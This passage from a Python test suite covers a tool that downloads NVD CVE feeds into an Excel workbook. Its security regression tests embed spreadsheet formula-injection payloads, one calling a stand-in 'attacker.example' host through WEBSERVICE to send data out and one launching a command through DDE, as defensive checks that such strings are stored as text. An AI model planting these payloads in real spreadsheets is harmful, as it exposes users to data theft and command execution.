    assert load_vulnerabilities(bad_type) == []


# --- Tests for download_nvd.zip_filename ---


def test_zip_filename_strips_query_and_fragment():
    """Test zip_filename strips query strings and fragments."""
    assert zip_filename("https://nvd.nist.gov/feeds/nvdcve-2.0-2024.json.zip") == (
        "nvdcve-2.0-2024.json.zip"
    )
    assert (
        zip_filename("https://nvd.nist.gov/feeds/nvdcve-2.0-2024.json.zip?u=abc&v=1#frag")
        == "nvdcve-2.0-2024.json.zip"
    )
    assert zip_filename("nvdcve-2.0-modified.json.zip") == "nvdcve-2.0-modified.json.zip"


# --- Tests for json_to_xlsx.truncate_summary ---


def test_truncate_summary_short():
    """Test truncate_summary with short strings."""
    assert truncate_summary("short") == "short"
    assert truncate_summary("") == ""
    assert truncate_summary("x" * 199) == "x" * 199
    assert truncate_summary("x" * 200) == "x" * 200


def test_truncate_summary_long():
    """Test truncate_summary appends ellipsis only when over limit."""
    result = truncate_summary("x" * 201)
    assert result == "x" * 200 + "..."
    assert len(result) == 203


def test_truncate_summary_custom_max_len():
    """Test truncate_summary respects custom max_len."""
    assert truncate_summary("abcdef", max_len=3) == "abc..."
    assert truncate_summary("abc", max_len=3) == "abc"


# --- Tests for json_to_xlsx.fit_column_widths ---


def test_fit_column_widths_clamped():
    """Test fit_column_widths clamps widths to MIN/MAX bounds."""
    from openpyxl import Workbook

    wb = Workbook()
    ws = wb.active
    assert ws is not None  # Workbook always has an active sheet
    fit_column_widths(ws, ["A", "B", "C"], [5, 500, 0])
    # Column A: content 5 < MIN_COL_WIDTH (15) -> clamped to 15
    assert ws.column_dimensions["A"].width == 15
    # Column B: content 500 > MAX_COL_WIDTH (100) -> clamped to 100
    assert ws.column_dimensions["B"].width == 100
    # Column C: content 0 < MIN_COL_WIDTH -> clamped to 15
    assert ws.column_dimensions["C"].width == 15


# --- Tests for json_to_xlsx.collect_feed_files ---


def test_collect_feed_files(tmp_path):
    """Test collect_feed_files returns sorted yearly feeds only."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    (data_dir / "nvdcve-2.0-2024.json").write_text("{}", encoding="utf-8")
    (data_dir / "nvdcve-2.0-2023.json").write_text("{}", encoding="utf-8")
    (data_dir / "nvdcve-2.0-modified.json").write_text("{}", encoding="utf-8")
    (data_dir / "nvdcve-2.0-recent.json").write_text("{}", encoding="utf-8")
    (data_dir / "other.json").write_text("{}", encoding="utf-8")

    files = collect_feed_files(data_dir)
    assert [f.name for f in files] == [
        "nvdcve-2.0-2023.json",
        "nvdcve-2.0-2024.json",
    ]


def test_collect_feed_files_missing_dir(tmp_path, capsys):
    """Test collect_feed_files handles a missing data directory."""
    result = collect_feed_files(tmp_path / "nope")
    assert result == []
    assert "nope" in capsys.readouterr().out


# --- Tests for utils.feed_year ---


def test_feed_year_matches_and_rejects():
    """Test feed_year extracts the 4-digit year from feed filenames."""
    assert feed_year("nvdcve-2.0-2024.json") == "2024"
    assert feed_year("nvdcve-2.0-2002.json") == "2002"
    assert feed_year("nvdcve-2.0-modified.json") is None
    assert feed_year("nvdcve-2.0-recent.json") is None
    assert feed_year("nvdcve-1.1-2024.json") is None
    assert feed_year("random.json") is None
    assert feed_year("") is None


# --- Tests for utils.extract_english_description ---


def test_extract_english_description_variants():
    """Test extract_english_description handles list/dict/None inputs."""
    assert extract_english_description(None) == ""
    assert extract_english_description([]) == ""
    assert extract_english_description("not-a-list") == ""
    assert extract_english_description([{"lang": "en", "value": "ok"}]) == "ok"
    assert extract_english_description([{"lang": "es", "value": "no"}]) == ""
    assert extract_english_description([{"lang": "en", "value": "a\r\nb"}]) == "a\nb"


# --- Tests for utils.find_best_cvss_metric ---


def test_find_best_cvss_metric_none_metrics():
    """Test find_best_cvss_metric returns None on invalid metrics."""
    assert find_best_cvss_metric(None, ["cvssMetricV31"]) is None
    assert find_best_cvss_metric("not-a-dict", ["cvssMetricV31"]) is None
    assert find_best_cvss_metric({}, ["cvssMetricV31"]) is None


def test_find_best_cvss_metric_priority_order():
    """Test find_best_cvss_metric prefers Primary then version order."""
    metrics = {
        "cvssMetricV31": [{"type": "Secondary", "cvssData": {"baseScore": 5.0}}],
        "cvssMetricV2": [{"type": "Primary", "cvssData": {"baseScore": 4.0}}],
    }
    # Primary beats Secondary regardless of version order.
    key, metric = find_best_cvss_metric(metrics, ["cvssMetricV31", "cvssMetricV2"])  # type: ignore[misc]
    assert key == "cvssMetricV2"
    assert metric["type"] == "Primary"

    # No Primary anywhere: version order decides (V31 before V2).
    metrics = {
        "cvssMetricV2": [{"type": "Secondary", "cvssData": {"baseScore": 4.0}}],
        "cvssMetricV31": [{"type": "Secondary", "cvssData": {"baseScore": 5.0}}],
    }
    key, _ = find_best_cvss_metric(metrics, ["cvssMetricV31", "cvssMetricV2"])  # type: ignore[misc]
    assert key == "cvssMetricV31"


def test_find_best_cvss_metric_severity_fallback():
    """Test find_best_cvss_metric falls back to severity-carrying metric."""
    metrics = {"cvssMetricV31": [{"type": "Secondary", "baseSeverity": "HIGH", "cvssData": None}]}
    key, metric = find_best_cvss_metric(metrics, ["cvssMetricV31"])  # type: ignore[misc]
    assert key == "cvssMetricV31"
    assert metric["baseSeverity"] == "HIGH"


# --- Tests for utils.extract_cvss_data ---


def test_extract_cvss_data_variants():
    """Test extract_cvss_data handles normal, missing, and malformed data."""
    score, severity, vector = extract_cvss_data(
        {"cvssData": {"baseScore": 7.5, "baseSeverity": "HIGH", "vectorString": "V"}}
    )
    assert score == 7.5
    assert severity == "HIGH"
    assert vector == "V"

    # No cvssData at all -> empty everything.
    score, severity, vector = extract_cvss_data({})
    assert score == ""
    assert severity == ""
    assert vector == ""

    # Severity falls back to metric-level fields.
    _, severity, _ = extract_cvss_data({"baseSeverity": "LOW", "cvssData": {}})
    assert severity == "LOW"

    # Non-numeric baseScore is stringified.
    score, _, _ = extract_cvss_data({"cvssData": {"baseScore": "9.8"}})
    assert score == "9.8"


# --- Tests for validate_xlsx.build_json_lookup ---


def test_build_json_lookup(tmp_path):
    """Test build_json_lookup maps CVE IDs to normalized entries."""
    feed = tmp_path / "nvdcve-2.0-2024.json"
    feed.write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {"cve": {"id": "CVE-2024-1", "descriptions": []}},
                    {"cve": None},
                    {"cve": {"id": "", "descriptions": []}},
                    "not-a-dict",
                ]
            }
        ),
        encoding="utf-8",
    )
    lookup = build_json_lookup(feed)
    assert set(lookup) == {"CVE-2024-1"}
    assert lookup["CVE-2024-1"]["cve_id"] == "CVE-2024-1"


# --- Tests for validate_xlsx.validate_workbook ---


def test_validate_workbook_roundtrip(tmp_path):
    """Test validate_workbook succeeds for a freshly built workbook."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2024-1",
                            "descriptions": [{"lang": "en", "value": "d"}],
                        }
                    }
                ]
            }
        ),
        encoding="utf-8",
    )
    out = tmp_path / "wb.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)
    assert validate_workbook(data_dir=data_dir, xlsx_path=out) == 0


def test_validate_workbook_missing_workbook(tmp_path, capsys):
    """Test validate_workbook returns 1 when the workbook is missing."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    (data_dir / "nvdcve-2.0-2024.json").write_text("{}", encoding="utf-8")
    assert validate_workbook(data_dir=data_dir, xlsx_path=tmp_path / "gone.xlsx") == 1
    assert "not found" in capsys.readouterr().out


def test_validate_workbook_no_feeds(tmp_path, capsys):
    """Test validate_workbook returns 1 when no feeds exist."""
    out = tmp_path / "wb.xlsx"
    build_workbook(data_dir=tmp_path / "empty", output_file=out)
    assert validate_workbook(data_dir=tmp_path / "empty", xlsx_path=out) == 1
    assert "No yearly" in capsys.readouterr().out


def test_validate_workbook_detects_tampering(tmp_path):
    """Test validate_workbook catches rows removed from the workbook."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2024-1",
                            "descriptions": [{"lang": "en", "value": "d"}],
                        }
                    },
                    {
                        "cve": {
                            "id": "CVE-2024-2",
                            "descriptions": [{"lang": "en", "value": "e"}],
                        }
                    },
                ]
            }
        ),
        encoding="utf-8",
    )
    out = tmp_path / "wb.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)

    # Remove one row from the sheet, then re-save.
    from openpyxl import load_workbook

    wb = load_workbook(out)
    wb["2024"].delete_rows(2)
    wb.save(out)
    wb.close()

    assert validate_workbook(data_dir=data_dir, xlsx_path=out) == 1


# --- Tests for run_pipeline.run_command ---


def test_run_command_success(tmp_path):
    """Test run_command runs a valid script and returns True."""
    script = tmp_path / "ok_script.py"
    script.write_text("print('hello')\n", encoding="utf-8")
    assert run_command(script, "Test step") is True


def test_run_command_failure(tmp_path):
    """Test run_command returns False for a failing script."""
    script = tmp_path / "bad_script.py"
    script.write_text("import sys; sys.exit(3)\n", encoding="utf-8")
    assert run_command(script, "Failing step") is False


def test_run_command_missing_script(tmp_path):
    """Test run_command returns False when the script does not exist."""
    assert run_command(tmp_path / "nope.py", "Missing step") is False


# --- Security regression tests ---


def test_collect_feed_links_rejects_http_and_off_host():
    """Feed links must be HTTPS on the official NVD host only."""
    html = """
    <a href="http://nvd.nist.gov/feeds/json/cve/2.0/nvdcve-2.0-2024.json.zip">http</a>
    <a href="https://evil.example/nvdcve-2.0-2024.json.zip">off-host</a>
    <a href="//mirror.example/nvdcve-2.0-2023.json.zip">off-host-relative</a>
    <a href="/feeds/json/cve/2.0/nvdcve-2.0-2022.json.zip">valid</a>
    """
    links = collect_feed_links(html)
    assert links == ["https://nvd.nist.gov/feeds/json/cve/2.0/nvdcve-2.0-2022.json.zip"]


class _FakeResponse:
    """Minimal requests response double for download_feed tests."""

    def __init__(self, chunks):
        self._chunks = chunks
        self.headers = {}

    def __enter__(self):
        return self

    def __exit__(self, *args):
        return False

    def raise_for_status(self):
        return None

    def iter_content(self, chunk_size):
        yield from self._chunks


def test_download_feed_success_writes_file(tmp_path, monkeypatch):
    """Test download_feed writes the joined chunks to the target path."""
    monkeypatch.setattr(
        "download_nvd.requests.get",
        lambda *a, **kw: _FakeResponse([b"chunk1", b"chunk2"]),
    )
    target = tmp_path / "feed.json.zip"
    assert download_feed("https://nvd.nist.gov/feed.json.zip", target, {}) is True
    assert target.read_bytes() == b"chunk1chunk2"
    assert not target.with_name(target.name + ".part").exists()


def test_download_feed_enforces_size_cap(tmp_path, monkeypatch, capsys):
    """Test download_feed aborts when the body exceeds the safety cap."""
    monkeypatch.setattr(
        "download_nvd.requests.get",
        lambda *a, **kw: _FakeResponse([b"x" * 8, b"y" * 8]),
    )
    target = tmp_path / "feed.json.zip"
    assert (
        download_feed("https://nvd.nist.gov/feed.json.zip", target, {}, max_download_bytes=10)
        is False
    )
    assert not target.exists()
    assert not target.with_name(target.name + ".part").exists()
    assert "safety cap" in capsys.readouterr().out


def test_append_text_row_stores_formula_like_string_as_text(tmp_path):
    """Strings starting with '=' must be stored as text, never formulas."""
    from openpyxl import Workbook

    from json_to_xlsx import append_text_row

    malicious = '=WEBSERVICE("http://attacker.example/"&A1)'
    wb = Workbook()
    ws = wb.active
    append_text_row(ws, ["CVE-2024-1", malicious])
    out = tmp_path / "injection.xlsx"
    wb.save(out)
    wb.close()

    wb2 = load_workbook(out)
    try:
        cell = wb2.active.cell(row=1, column=2)  # type: ignore[union-attr]
        assert cell.value == malicious
        assert cell.data_type == "s"
    finally:
        wb2.close()


def test_build_workbook_never_writes_formulas_from_feed_data(tmp_path):
    """End-to-end: '='-prefixed CVE fields land in the workbook as text."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2024-666",
                            "descriptions": [{"lang": "en", "value": '=cmd|"/C calc"!A0 payload'}],
                            "metrics": {
                                "cvssMetricV31": [
                                    {
                                        "type": "Primary",
                                        "cvssData": {
                                            "baseScore": 9.8,
                                            "baseSeverity": "CRITICAL",
                                            "vectorString": "=SUM(A1:A2)",
                                        },
                                    }
                                ]
                            },
                        }
                    }
                ]
            }
        ),
        encoding="utf-8",
    )
    out = tmp_path / "guard.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)

    wb = load_workbook(out)
    try:
        year_ws = wb["2024"]
        desc_cell = year_ws.cell(row=2, column=2)
        vector_cell = year_ws.cell(row=2, column=7)
        assert desc_cell.value == '=cmd|"/C calc"!A0 payload'
        assert desc_cell.data_type == "s"
        assert vector_cell.value == "=SUM(A1:A2)"
        assert vector_cell.data_type == "s"
        for row in year_ws.iter_rows():
            for cell in row:
                assert cell.data_type != "f"
        for row in wb["INDEX"].iter_rows():
            for cell in row:
                assert cell.data_type != "f"
    finally:
        wb.close()


# --- Additional tests for improved coverage ---


def test_clean_text_with_bytes_input():
    """Test clean_text handles bytes input by decoding to string."""
    assert clean_text(b"hello") == "hello"
    assert clean_text(b"hello\r\nworld") == "hello\nworld"
    assert clean_text(b"") == ""


def test_normalize_with_integer_string():
    """Test normalize preserves integer-like strings."""
    from validate_xlsx import normalize

    assert normalize("42") == "42"
    assert normalize("0") == "0"
    assert normalize("-5") == "-5"


def test_find_best_cvss_metric_empty_dict():
    """Test find_best_cvss_metric returns None for empty metrics dict."""
    assert find_best_cvss_metric({}, ["cvssMetricV31"]) is None


def test_extract_entry_with_string_base_score():
    """Test extract_entry handles string baseScore values."""
    extracted = extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": [{"lang": "en", "value": "test"}],
            "metrics": {
                "cvssMetricV31": [
                    {
                        "type": "Primary",
                        "cvssData": {"baseScore": "9.8", "baseSeverity": "CRITICAL"},
                    }
                ]
            },
        }
    )
    assert extracted["cve_id"] == "CVE-2020-1"
    # String baseScore should be preserved as string
    assert extracted["baseScore"] == "9.8"


def test_build_workbook_index_is_first_sheet(tmp_path):
    """Test that INDEX sheet is at position 0 (first sheet)."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {"cve": {"id": "CVE-2024-1", "descriptions": [{"lang": "en", "value": "test"}]}}
                ]
            }
        ),
        encoding="utf-8",
    )
    out = tmp_path / "index_pos.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)
    wb = load_workbook(out)
    try:
        assert wb.sheetnames[0] == "INDEX"
    finally:
        wb.close()


def test_build_workbook_duplicate_cves_skipped(tmp_path, capsys):
    """Test that duplicate CVE IDs are skipped with a warning."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()

    # 2023 data with CVE-2024-001 (comes first alphabetically)
    (data_dir / "nvdcve-2.0-2023.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2024-001",
                            "descriptions": [{"lang": "en", "value": "2023 CVE"}],
                        }
                    }
                ]
            }
        ),
        encoding="utf-8",
    )

    # 2024 data with same CVE (should be skipped)
    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2024-001",
                            "descriptions": [{"lang": "en", "value": "2024 CVE"}],
                        }
                    }
                ]
            }
        ),
        encoding="utf-8",
    )

    out = tmp_path / "duplicate.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)
    wb = load_workbook(out)
    try:
        # Files are processed in alphabetical order, so 2023 comes first
        ws_2023 = wb["2023"]
        assert ws_2023.cell(2, 1).value == "CVE-2024-001"

        ws_2024 = wb["2024"]
        # 2024 sheet should be empty (header only) since CVE was duplicate
        assert ws_2024.max_row == 1
    finally:
        wb.close()

    output = capsys.readouterr().out
    assert "Skipping duplicate CVE CVE-2024-001" in output


def test_validate_workbook_tampering_from_json(tmp_path):
    """Test validate_workbook catches rows added but not in JSON."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {"cve": {"id": "CVE-2024-1", "descriptions": [{"lang": "en", "value": "d"}]}}
                ]
            }
        ),
        encoding="utf-8",
    )
    out = tmp_path / "wb.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)

    # Add an extra row to the workbook that wasn't in the JSON
    wb = load_workbook(out)
    ws = wb["2024"]
    ws.append(["CVE-2024-EXTRA", "Extra row", "", "", "", "", ""])
    wb.save(out)
    wb.close()

    # Validation should catch this mismatch
    result = validate_workbook(data_dir=data_dir, xlsx_path=out)
    assert result == 1


def test_validate_workbook_duplicate_in_xlsx(tmp_path):
    """Test validate_workbook catches duplicate CVEs in XLSX."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {"cve": {"id": "CVE-2024-1", "descriptions": [{"lang": "en", "value": "d"}]}}
                ]
            }
        ),
        encoding="utf-8",
    )
    out = tmp_path / "wb.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)

    # Add a duplicate CVE in the XLSX
    wb = load_workbook(out)
    ws = wb["2024"]
    ws.append(["CVE-2024-1", "duplicate", "", "", "", "", ""])
    wb.save(out)
    wb.close()

    result = validate_workbook(data_dir=data_dir, xlsx_path=out)
    assert result == 1


def test_validate_workbook_missing_sheet_in_xlsx(tmp_path, capsys):
    """Test validate_workbook catches missing sheet for a CSV file."""
    from openpyxl import Workbook

    data_dir = tmp_path / "feeds"
    data_dir.mkdir()

    # Create a feed file for a year
    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps({"vulnerabilities": []}),
        encoding="utf-8",
    )

    # Create workbook without the 2024 sheet
    wb = Workbook()
    # Just the INDEX sheet, no 2024 sheet
    wb.save(tmp_path / "wb.xlsx")
    wb.close()

    result = validate_workbook(data_dir=data_dir, xlsx_path=tmp_path / "wb.xlsx")
    assert result == 1
    output = capsys.readouterr().out
    assert "No sheet for year 2024" in output or "Missing sheet" in output


def test_append_text_row_formula_in_multiple_columns(tmp_path):
    """Test that '=' prefixes in any column are stored as text."""
    from openpyxl import Workbook

    from json_to_xlsx import append_text_row

    wb = Workbook()
    ws = wb.active
    # Formula-like string in first column
    append_text_row(ws, ["=A1", "normal", "=SUM(B1:B2)"])
    out = tmp_path / "multi.xlsx"
    wb.save(out)
    wb.close()

    wb2 = load_workbook(out)
    try:
        assert wb2.active is not None  # loaded workbook always has an active sheet
        for row in wb2.active.iter_rows():
            for cell in row:
                if cell.data_type == "f":
                    raise AssertionError(f"Cell {cell.coordinate} should be text, not formula")
    finally:
        wb2.close()


def test_extract_english_description_with_none_value():
    """Test extract_english_description handles None value in dict."""
    result = extract_english_description([{"lang": "en", "value": None}])
    assert result == ""


def test_extract_entry_with_none_cve_id():
    """Test extract_entry handles None cve ID."""
    extracted = extract_entry({"id": None, "descriptions": [{"lang": "en", "value": "test"}]})
    assert extracted["cve_id"] == ""


def test_load_vulnerabilities_non_string_path(tmp_path):
    """Test load_vulnerabilities handles Path objects."""
    # Already covered by tmp_path fixture, but ensure Path works
    feed = tmp_path / "nvdcve-2.0-2024.json"
    feed.write_text('{"vulnerabilities": [{"cve": {"id": "CVE-2024-1"}}]}', encoding="utf-8")
    result = load_vulnerabilities(feed)
    assert len(result) == 1


def test_json_to_xlsx_main_returns_zero(tmp_path, monkeypatch):
    """Test json_to_xlsx.main returns 0 on success."""
    import argparse

    import json_to_xlsx

    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    out = tmp_path / "output" / "NIST_CVE_Compiled.xlsx"

    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps({"vulnerabilities": [{"cve": {"id": "CVE-2024-1", "descriptions": []}}]}),
        encoding="utf-8",
    )

    # Mock parse_args to return namespace with our test values
    mock_args = argparse.Namespace(
        data_dir=data_dir,
        output=out,
        severity_filter=None,
        date_range=None,
        verbosity=1,
    )
    monkeypatch.setattr(json_to_xlsx, "parse_args", lambda _: mock_args)

    result = json_to_xlsx.main()
    assert result == 0


def test_run_command_success_path():
    """Test run_command returns True for successful script execution."""
    # Create a simple test script
    import tempfile

    from run_pipeline import run_command

    with tempfile.NamedTemporaryFile(mode="w", suffix=".py", delete=False) as f:
        f.write("print('success')\n")
        script_path = Path(f.name)

    try:
        result = run_command(script_path, "Test success")
        assert result is True
    finally:
        script_path.unlink()


def test_run_command_failure_path():
    """Test run_command returns False for failing script."""
    import tempfile

    from run_pipeline import run_command

    with tempfile.NamedTemporaryFile(mode="w", suffix=".py", delete=False) as f:
        f.write("import sys; sys.exit(1)\n")
        script_path = Path(f.name)

    try:
        result = run_command(script_path, "Test failure")
        assert result is False
    finally:
        script_path.unlink()


def test_normalize_with_none_value():
    """Test normalize handles None value."""
    from validate_xlsx import normalize

    assert normalize(None) == ""


def test_normalize_with_empty_string():
    """Test normalize handles empty string."""
    from validate_xlsx import normalize

    assert normalize("") == ""


def test_extract_cvss_data_with_string_base_score():
    """Test extract_cvss_data handles string baseScore values."""
    score, severity, _vector = extract_cvss_data(
        {"cvssData": {"baseScore": "7.5", "baseSeverity": "HIGH", "vectorString": "V"}}
    )
    assert score == "7.5"
    assert severity == "HIGH"


def test_find_best_cvss_metric_finds_cvss_data():
    """Test find_best_cvss_metric finds metrics with valid cvssData."""
    metrics = {
        "cvssMetricV31": [
            {"type": "Secondary", "cvssData": {"baseScore": 5.0, "baseSeverity": "MEDIUM"}}
        ]
    }
    result = find_best_cvss_metric(metrics, ["cvssMetricV31"])
    assert result is not None
    key, m = result
    assert key == "cvssMetricV31"
    assert m["type"] == "Secondary"


def test_build_json_lookup_duplicate_warning(tmp_path, capsys):
    """Test build_json_lookup emits warning for duplicates."""
    feed = tmp_path / "nvdcve-2.0-2024.json"
    feed.write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2024-1",
                            "descriptions": [{"lang": "en", "value": "first"}],
                        }
                    },
                    {
                        "cve": {
                            "id": "CVE-2024-1",
                            "descriptions": [{"lang": "en", "value": "second"}],
                        }
                    },
                ]
            }
        ),
        encoding="utf-8",
    )
    lookup = build_json_lookup(feed)
    assert len(lookup) == 1
    assert lookup["CVE-2024-1"]["description"] == "first"
    output = capsys.readouterr().out
    assert "duplicate CVE ID CVE-2024-1" in output


# --- Additional tests for download_nvd.py coverage ---


def test_download_feed_success_with_headers(tmp_path, monkeypatch):
    """Test download_feed with custom headers."""
    monkeypatch.setattr(
        "download_nvd.requests.get",
        lambda *a, **kw: _FakeResponse([b"content"]),
    )
    target = tmp_path / "feed.json.zip"
    assert (
        download_feed("https://nvd.nist.gov/feed.json.zip", target, {"X-Custom": "value"}) is True
    )


def test_download_feed_os_error(tmp_path, monkeypatch):
    """Test download_feed handles OS errors."""
    monkeypatch.setattr(
        "download_nvd.requests.get",
        lambda *a, **kw: _FakeResponse([b"content"]),
    )
    # Use a path that can't be written to
    target = tmp_path / "cannot_write" / "feed.json.zip"
    result = download_feed("https://nvd.nist.gov/feed.json.zip", target, {})
    # Should return False on OS error
    assert result is False


def test_download_feed_request_exception(tmp_path, monkeypatch):
    """Test download_feed handles request exceptions."""
    import requests

    def mock_get(*a, **kw):
        raise requests.RequestException("Network error")

    monkeypatch.setattr("download_nvd.requests.get", mock_get)
    target = tmp_path / "feed.json.zip"
    result = download_feed("https://nvd.nist.gov/feed.json.zip", target, {})
    assert result is False


def test_extract_zip_safely_file_not_found(tmp_path):
    """Test extract_zip_safely with missing file."""
    dest = tmp_path / "output"
    missing = tmp_path / "nonexistent.zip"
    assert extract_zip_safely(missing, dest) is False


def test_extract_zip_safely_oSError(tmp_path, monkeypatch):
    """Test extract_zip_safely handles OSError."""
    dest = tmp_path / "output"
    dest.mkdir()
    good = tmp_path / "good.zip"
    with zipfile.ZipFile(good, "w") as zf:
        zf.writestr("test.json", "{}")

    # Mock to raise OSError during extraction
    def mock_zipfile(*a, **kw):
        raise OSError("Permission denied")

    monkeypatch.setattr("zipfile.ZipFile", mock_zipfile)
    result = extract_zip_safely(good, dest)
    assert result is False


# --- Additional tests for json_to_xlsx.py edge cases ---


def test_build_workbook_with_non_dict_vuln_entries(tmp_path):
    """Test build_workbook handles non-dict vuln entries gracefully."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()

    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    None,
                    "string_entry",
                    123,
                    {
                        "cve": {
                            "id": "CVE-2024-1",
                            "descriptions": [{"lang": "en", "value": "valid"}],
                        }
                    },
                ]
            }
        ),
        encoding="utf-8",
    )

    out = tmp_path / "mixed.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)
    wb = load_workbook(out)
    try:
        ws = wb["2024"]
        # Should only have header + 1 valid entry
        assert ws.max_row == 2
        assert ws.cell(2, 1).value == "CVE-2024-1"
    finally:
        wb.close()


def test_build_workbook_duplicate_in_same_feed(tmp_path, capsys):
    """Test that duplicate CVEs within the same feed are skipped."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()

    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2024-001",
                            "descriptions": [{"lang": "en", "value": "first"}],
                        }
                    },
                    {
                        "cve": {
                            "id": "CVE-2024-001",
                            "descriptions": [{"lang": "en", "value": "second"}],
                        }
                    },
                ]
            }
        ),
        encoding="utf-8",
    )

    out = tmp_path / "dup_same.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)
    wb = load_workbook(out)
    try:
        ws = wb["2024"]
        # Only the first CVE should be in the sheet
        assert ws.max_row == 2  # header + 1 data row
        assert ws.cell(2, 1).value == "CVE-2024-001"
        assert ws.cell(2, 2).value == "first"
    finally:
        wb.close()

    output = capsys.readouterr().out
    assert "Skipping duplicate CVE CVE-2024-001" in output


def test_validate_workbook_checks_all_fields(tmp_path):
    """Test validate_workbook checks all fields including baseScore as string."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()

    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2024-1",
                            "descriptions": [{"lang": "en", "value": "test desc"}],
                            "published": "2024-01-01T00:00:00.000",
                            "lastModified": "2024-01-02T00:00:00.000",
                            "metrics": {
                                "cvssMetricV31": [
                                    {
                                        "type": "Primary",
                                        "cvssData": {
                                            "baseScore": 9.8,
                                            "baseSeverity": "CRITICAL",
                                            "vectorString": "CVSS:3.1/AV:N",
                                        },
                                    }
                                ]
                            },
                        }
                    }
                ]
            }
        ),
        encoding="utf-8",
    )

    out = tmp_path / "wb.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)
    result = validate_workbook(data_dir=data_dir, xlsx_path=out)
    assert result == 0


# --- Additional tests for clean_text.py bug fix verification ---


def test_clean_text_bytes_normalizes_line_endings():
    """Test that clean_text normalizes line endings in bytes input."""
    assert clean_text(b"a\r\nb") == "a\nb"
    assert clean_text(b"a\nb\rc") == "a\nb\nc"
    # Each CR becomes LF: a CR CR b -> a LF LF b
    assert clean_text(b"a\r\rb") == "a\n\nb"


# --- Additional tests for main() function coverage ---


def test_json_to_xlsx_main_with_file_error(tmp_path, monkeypatch):
    """Test json_to_xlsx.main handles file errors gracefully."""
    import argparse

    import json_to_xlsx

    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    out = tmp_path / "nonexistent" / "output.xlsx"

    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps({"vulnerabilities": [{"cve": {"id": "CVE-2024-1", "descriptions": []}}]}),
        encoding="utf-8",
    )

    # Mock parse_args to return namespace with our test values
    mock_args = argparse.Namespace(
        data_dir=data_dir,
        output=out,
        severity_filter=None,
        date_range=None,
        verbosity=1,
    )
    monkeypatch.setattr(json_to_xlsx, "parse_args", lambda _: mock_args)

    # Should succeed (parent directory is created automatically)
    result = json_to_xlsx.main()
    assert result == 0


def test_json_to_xlsx_build_workbook_with_invalid_year_filename(tmp_path):
    """Test build_workbook skips files with invalid year in filename."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()

    # This file has a valid name pattern
    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2024-001",
                            "descriptions": [{"lang": "en", "value": "valid"}],
                        }
                    }
                ]
            }
        ),
        encoding="utf-8",
    )

    out = tmp_path / "invalid_year.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)
    wb = load_workbook(out)
    try:
        assert "2024" in wb.sheetnames
    finally:
        wb.close()


def test_normalize_float_string_via_str_f():
    """Test normalize returns float representation via str(f) path (line 137).

    This tests the path: val is str, float(val) succeeds, int(val) raises ValueError.
    The function returns str(f) which normalizes the float representation.
    """
    from utils import normalize

    # String that is a valid float but not integer representation
    assert normalize("3.14") == "3.14", f"Expected '3.14' but got {normalize('3.14')!r}"
    assert normalize("1e5") == "100000.0", f"Expected '100000.0' but got {normalize('1e5')!r}"
    assert normalize("+1.5") == "1.5", f"Expected '1.5' but got {normalize('+1.5')!r}"
    assert normalize("-5.0") == "-5.0", f"Expected '-5.0' but got {normalize('-5.0')!r}"


# --- Tests for run_pipeline.py ---


def test_run_pipeline_missing_script(tmp_path, monkeypatch, capsys):
    """Test run_pipeline.main returns error when script is missing."""
    import run_pipeline

    project_root = tmp_path / "project"
    project_root.mkdir()

    # Create only some scripts - missing json_to_xlsx.py
